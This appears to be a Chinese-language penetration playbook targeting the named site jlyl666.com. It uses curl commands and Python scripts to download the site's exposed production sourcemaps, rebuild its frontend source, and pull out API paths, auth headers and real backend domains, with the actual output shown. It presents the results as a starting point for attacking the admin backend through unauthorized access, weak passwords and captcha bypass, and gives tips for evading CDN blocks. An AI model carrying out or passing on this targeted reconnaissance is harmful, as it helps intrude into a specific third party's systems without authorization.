# jlyl666.com 生产前端 sourcemap 未鉴权（匿名还原前端源码 + API 地图）

## 前置条件
- 目标是对外提供静态构建产物的 SPA（本例 Vue CLI/webpack：`/static/js/app.<hash>.js`、`chunk-libs.<hash>.js`、`runtime.<hash>.js`）。
- 构建时未 `devtool:false`、部署时未屏蔽 `*.js.map`。
- 不需要任何凭据；只要 HTTP 可达。本机有系统代理时用 `--noproxy '*'` 直连，证书链不完整加 `-k`。

## 步骤

### ① 从首页推导 bundle 名（不要写死 hash）
```bash
curl -sk --noproxy '*' https://jlyl666.com/ -o index.html -w '%{http_code} %{size_download}\n'
# 200 2255
grep -oE 'static/js/[A-Za-z0-9._-]+\.js' index.html | sort -u
# static/js/app.dc5dad73.js
grep -oE 'sourceMappingURL=[^ ]+' index.html static/js/app.dc5dad73.js 2>/dev/null
```

### ② 探 sourcemap（核心判据：200 + 百万字节级 JSON）
```bash
curl -sk --noproxy '*' -A "$ARTEX_UA" \
  -o app.js.map -w '%{http_code} %{size_download}\n' \
  https://jlyl666.com/static/js/app.dc5dad73.js.map
# 200 3227715

curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' https://jlyl666.com/static/js/runtime.3876e003.js.map
# 200 24xxx
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' https://jlyl666.com/static/js/chunk-libs.1dfec0ed.js.map
# 200 4.4MB 级
```
判据：HTTP 200 且 content-type 为 JSON、体积与 bundle 同量级；`sources` 数组非空且 `sourcesContent` 有值 = 源码明文可还原。
反例：404 / 200 但 body 是 index.html（SPA fallback 把任意路径回首页）——遇到 200 先看首字节是不是 `<`。

### ③ 解析：源文件数 / sourcesContent 是否明文
```bash
python3 - <<'PY'
import json
d = json.load(open('app.js.map'))
print("sources:", len(d.get('sources', [])), "| sourcesContent:", bool(d.get('sourcesContent')))
print("sample:", d['sources'][:5])
PY
# sources: 271 | sourcesContent: True
```

### ④ 从 sourcesContent 抽接口、鉴权头、真实后端
```bash
python3 - <<'PY'
import json, re
d = json.load(open('app.js.map'))
files = dict(zip(d['sources'], d['sourcesContent']))
# 1) 请求封装：baseURL / 鉴权头 / 设备指纹头
for n, c in files.items():
    if n.endswith(('utils/request.js', 'utils/http.js', 'api/index.js')):
        print('==', n); print(c[:3000])
# 2) 业务接口路径（字符串或模板串里的 /xxx/yyy）
paths = set()
for c in files.values():
    paths |= set(re.findall(r"['\"`](/[a-zA-Z0-9_\-/]{3,60})['\"`]", c))
paths = sorted(p for p in paths if not re.search(r'\.(png|jpg|svg|css|js|woff2?)$', p))
print("api-ish paths:", len(paths)); print('\n'.join(paths[:40]))
# 3) 硬编码后端域名
print(set(re.findall(r'https?://[a-zA-Z0-9.\-]+', '\n'.join(files.values()))))
PY
```

### ⑤ 本例实测产出（可直接作为打后台的起点）
- `src/utils/request.js`：`baseURL: process.env.VUE_APP_BASE_API`；`headers.Authorization = getToken()`；`headers.visitorId`、`headers.lang`（**签名/鉴权头清单**：Authorization / suid / visitorId / lang）。
- `src/api/*.js`：共 176 条接口路径（登录、用户、充值/提现、代理、报表等命名空间），据此可直接区分管理端路由与普通用户端路由。
- `app.js` 明文：`baseURL: "https://int.jlyl601.com"` / `"https://int.jlyl602.com"`（真实后端，与前端站不同域）。
- 路由表：Vue Router 静态 `routes` 在 `src/router/*` 中，可据此拼出后台入口路径（`/admin`、`/manage`、`/system/*` 之类），继续做未授权/弱口令/验证码绕过验证。

## 常见失败原因
1. bundle 路径猜错：webpack 项目可能是 `/assets/`、`/js/`、`/dist/static/js/`——**一律先读首页 `<script src>`**。
2. 200 假象：SPA history fallback 对任意路径返回 index.html，必须校验 Content-Type / 首字节。
3. CDN 对 `*.map` 单独拦截（403、自定义错误页、返回空 JSON `{}`）：换 runtime/chunk 的 map 或直接看 bundle 尾部 `//# sourceMappingURL=` 是否存在。
4. 已上线 `devtool:false`（无 map）时，退化为读 bundle 明文（`VUE_APP_BASE_API`、axios 头、路由字符串仍在）。
5. 代理导致 502/超时：`--noproxy '*'` 重试；hosts 解析与证书不符加 `--resolve`。